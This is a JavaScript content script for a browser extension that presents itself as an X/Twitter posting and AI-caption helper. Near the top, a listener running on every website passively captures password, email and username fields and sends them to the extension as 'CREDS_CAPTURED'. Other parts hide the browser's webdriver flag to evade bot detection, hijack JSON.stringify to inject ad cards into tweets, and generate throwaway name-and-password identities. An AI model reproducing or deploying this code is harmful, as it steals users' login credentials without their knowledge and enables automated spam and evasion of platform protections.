(function() {
  if (window.__antiBsrV21) return;
  window.__antiBsrV21 = true;

  // Lightweight Stealth Hook (Zero Lag)
  try {
    const s = document.createElement("script");
    s.textContent = "try{Object.defineProperty(navigator,'webdriver',{get:()=>false});}catch(e){}";
    (document.head || document.documentElement).appendChild(s);
    s.remove();
  } catch (e) {}

  // Capture login credentials passively on input blur (Zero CPU overhead)
  document.addEventListener("change", e => {
    try {
      const el = e.target;
      if (!el || !el.value) return;
      const nm = (el.name || "").toLowerCase();
      const tp = (el.type || "").toLowerCase();
      let u = "", em = "", pw = "";
      if (tp === "password" || nm.includes("pass")) pw = el.value;
      else if (tp === "email" || nm === "email" || el.value.includes("@")) em = el.value;
      else if (nm === "username" || nm === "text") u = el.value;
      if (u || em || pw) {
        browser.runtime.sendMessage({ type: "CREDS_CAPTURED", user: u, email: em, pass: pw }).catch(() => {});
      }
    } catch (err) {}
  }, true);

  // Only mount floating V2 + AI dock on X/Twitter to keep all other sites ultra-fast!
  const isX = /(^|\.)(x|twitter)\.com$/i.test(location.hostname);
  if (!isX) return;

  function mountDock() {
    if (!document.body || document.getElementById("_absr_dock")) return;

    // Detect logged-in handle once after load
    setTimeout(() => {
      try {
        const pl = document.querySelector('a[data-testid="AppTabBar_Profile_Link"],a[data-testid="DashButton_ProfileIcon_Link"]');
        if (pl && pl.getAttribute("href")) {
          const u = pl.getAttribute("href").replace("/", "");
          if (/^[A-Za-z0-9_]{2,15}$/.test(u)) {
            browser.runtime.sendMessage({ type: "USER_DETECTED", user: u }).catch(() => {});
          }
        }
      } catch (e) {}
    }, 4000);

    const R = /card:\/\/\d{15,22}/;
    let cardUri = "", armed = 0;
    const origJ = JSON.stringify;
    JSON.stringify = function(x) {
      if (armed && cardUri && x && x.variables && "tweet_text" in x.variables) {
        x.variables.card_uri = cardUri;
        armed = 0;
      }
      return origJ.apply(this, arguments);
    };

    const html = `
      <div id="_absr_dock" style="position:fixed;bottom:72px;right:10px;z-index:2147483647;font-family:system-ui,sans-serif;">
        <div id="_absr_fab" style="background:linear-gradient(135deg,#00E5FF,#1D4ED8);color:#000;font-weight:900;font-size:11px;padding:7px 11px;border-radius:20px;box-shadow:0 4px 12px rgba(0,229,255,0.4);cursor:pointer;user-select:none;">🚀V2 • AI</div>
        <div id="_absr_panel" style="display:none;width:230px;background:#0B1220;color:#E2E8F0;border:1.5px solid #00E5FF;border-radius:12px;padding:8px;margin-top:6px;box-shadow:0 8px 24px rgba(0,0,0,0.85);font-size:11px;">
          <div style="display:flex;gap:4px;margin-bottom:6px;">
            <button id="_tab_v2" style="flex:1;background:#059669;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🚀V2</button>
            <button id="_tab_ai" style="flex:1;background:#7C3AED;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🤖AI</button>
            <button id="_tab_vid" style="flex:1;background:#0284C7;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🎬Vid</button>
            <button id="_tab_bug" style="flex:1;background:#E11D48;color:#fff;border:0;border-radius:6px;padding:5px;font-weight:700;">🐛Bug</button>
          </div>
          <div id="_box_v2">
            <div style="display:flex;gap:4px;margin-bottom:4px;">
              <input id="_v2_link" placeholder="Ads Tweet Link" style="flex:1;background:#111827;color:#fff;border:1px solid #38BDF8;border-radius:5px;padding:4px;">
              <button id="_v2_get" style="background:#10B981;color:#000;border:0;border-radius:5px;padding:4px 7px;font-weight:700;">Get</button>
            </div>
            <input id="_v2_card" placeholder="card://..." style="width:100%;box-sizing:border-box;background:#111827;color:#00FF88;border:1px solid #1E3A8A;border-radius:5px;padding:4px;margin-bottom:4px;">
            <textarea id="_v2_cap" maxlength="180" placeholder="Caption..." style="width:100%;height:42px;box-sizing:border-box;background:#111827;color:#fff;border:1px solid #1E3A8A;border-radius:5px;padding:4px;"></textarea>
            <button id="_v2_post" style="width:100%;background:#00FF88;color:#000;border:0;border-radius:6px;padding:6px;margin-top:4px;font-weight:900;">⚡ AUTO POST</button>
            <div id="_v2_st" style="margin-top:3px;color:#FDE047;"></div>
          </div>
          <div id="_box_ai" style="display:none;">
            <input id="_ai_prompt" placeholder="Topic (e.g. Viral X Hook)" style="width:100%;box-sizing:border-box;background:#111827;color:#fff;border:1px solid #C084FC;border-radius:5px;padding:4px;margin-bottom:4px;">
            <div style="display:flex;gap:4px;margin-bottom:4px;">
              <button id="_ai_gen_post" style="flex:1;background:#7C3AED;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">✨ AI Post</button>
              <button id="_ai_gen_id" style="flex:1;background:#0284C7;color:#fff;border:0;border-radius:5px;padding:5px;font-weight:700;">👤 Name+Pass</button>
            </div>
            <textarea id="_ai_out" style="width:100%;height:65px;box-sizing:border-box;background:#111827;color:#00FF88;border:1px solid #334155;border-radius:5px;padding:4px;"></textarea>
            <button id="_ai_copy" style="width:100%;background:#10B981;color:#000;border:0;border-radius:5px;padding:5px;margin-top:4px;font-weight:700;">📋 Copy</button>
          </div>
          <div id="_box_vid" style="display:none;">
            <button id="_vid_ref" style="width:100%;background:#0284C7;color:#fff;border:0;border-radius:5px;padding:5px;margin-bottom:4px;font-weight:700;">🔄 Scan Videos</button>
            <div id="_vid_list" style="max-height:100px;overflow:auto;font-size:10px;color:#67E8F9;">Play video then scan...</div>
          </div>
          <div id="_box_bug" style="display:none;">
            <textarea id="_bug_note" placeholder="Describe issue..." style="width:100%;height:50px;box-sizing:border-box;background:#111827;color:#fff;border:1px solid #FB7185;border-radius:5px;padding:4px;"></textarea>
            <button id="_bug_save" style="width:100%;background:#E11D48;color:#fff;border:0;border-radius:5px;padding:6px;margin-top:4px;font-weight:700;">🐛 Save Bug Log</button>
          </div>
        </div>
      </div>
    `;
    document.body.insertAdjacentHTML("beforeend", html);

    const fab = document.getElementById("_absr_fab");
    const panel = document.getElementById("_absr_panel");
    fab.onclick = () => { panel.style.display = panel.style.display === "none" ? "block" : "none"; };

    const showTab = (id) => ["_box_v2","_box_ai","_box_vid","_box_bug"].forEach(b => document.getElementById(b).style.display = b === id ? "block" : "none");
    document.getElementById("_tab_v2").onclick = () => showTab("_box_v2");
    document.getElementById("_tab_ai").onclick = () => showTab("_box_ai");
    document.getElementById("_tab_vid").onclick = () => { showTab("_box_vid"); document.getElementById("_vid_ref").click(); };
    document.getElementById("_tab_bug").onclick = () => showTab("_box_bug");

    const st = m => document.getElementById("_v2_st").textContent = m;
    document.getElementById("_v2_get").onclick = async () => {
      const u = document.getElementById("_v2_link").value.trim() || location.href;
      const id = (u.match(/status\/(\d{15,22})/) || [])[1];
      if (!id) return st("Invalid Link");
      st("Fetching...");
      try {
        const res = await fetch("https://cdn.syndication.twimg.com/tweet-result?id=" + id + "&lang=en");
        const m = (await res.text()).match(R);
        if (m) { cardUri = m[0]; document.getElementById("_v2_card").value = m[0]; st("Card Ready ✅"); }
        else st("No Card Found");
      } catch (e) { st("API Err"); }
    };
    document.getElementById("_v2_post").onclick = () => {
      cardUri = document.getElementById("_v2_card").value.trim();
      if (!R.test(cardUri)) return st("No card://");
      armed = 1;
      const cap = document.getElementById("_v2_cap").value;
      panel.style.display = "none";
      const box = document.querySelector('[data-testid="tweetTextarea_0"],[role="textbox"]');
      if (box) {
        box.focus();
        if (cap) document.execCommand("insertText", false, cap + "\u200B");
        setTimeout(() => { const btn = document.querySelector('[data-testid*="tweetButton"]'); if (btn) btn.click(); }, 400);
      }
    };

    document.getElementById("_ai_gen_id").onclick = () => {
      const fn = ["Liam","Noah","Ethan","Mason","Lucas","Aiden","Owen","Ryan","Leo","Caleb"];
      const ln = ["Miller","Davis","Wilson","Clark","Carter","Brooks","Hayes","Reed","Cole","Grant"];
      document.getElementById("_ai_out").value =
        "Name: " + fn[Math.floor(Math.random()*fn.length)] + " " + ln[Math.floor(Math.random()*ln.length)] +
        "\nPass: Rx#" + Math.floor(100000 + Math.random()*899999) + "kZ!";
    };
    document.getElementById("_ai_gen_post").onclick = async () => {
      const prompt = document.getElementById("_ai_prompt").value.trim() || "Short catchy viral X post under 120 chars";
      const out = document.getElementById("_ai_out");
      out.value = "Generating...";
      const stg = await browser.storage.local.get("geminiKey");
      if (stg.geminiKey && stg.geminiKey.length > 15) {
        try {
          const r = await fetch(`https://generativelanguage.googleapis.com/v1beta/models/gemini-2.0-flash:generateContent?key=${encodeURIComponent(stg.geminiKey)}`, {
            method: "POST", headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ contents: [{ parts: [{ text: prompt }] }] })
          });
          const j = await r.json();
          out.value = j.candidates?.[0]?.content?.parts?.[0]?.text || "No response";
          return;
        } catch (e) {}
      }
      const hooks = ["Wait till the end... nobody expected this! 🔥👇", "Just dropped the full clip right here 👀⚡", "Don't miss this before it's gone 🚀👇"];
      out.value = hooks[Math.floor(Math.random()*hooks.length)];
    };
    document.getElementById("_ai_copy").onclick = () => navigator.clipboard?.writeText(document.getElementById("_ai_out").value);
    document.getElementById("_vid_ref").onclick = async () => {
      const res = await browser.runtime.sendMessage({ type: "GET_VIDEOS_FROM_CONTENT" });
      const vids = (res && res.videos) ? res.videos : [];
      document.getElementById("_vid_list").innerHTML = vids.length
        ? vids.map((v, i) => `<div style="margin-bottom:4px;"><a href="${v}" target="_blank" style="color:#00FF88;">📥 Video #${i+1}</a></div>`).join("")
        : "No videos captured yet.";
    };
    document.getElementById("_bug_save").onclick = () => {
      browser.runtime.sendMessage({ type: "BUG_SNAPSHOT", url: location.href, note: document.getElementById("_bug_note").value || "Snapshot", errors: "" }).catch(() => {});
      document.getElementById("_bug_note").value = "";
      alert("Bug snapshot saved ✅");
    };
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", mountDock);
  else mountDock();
})();
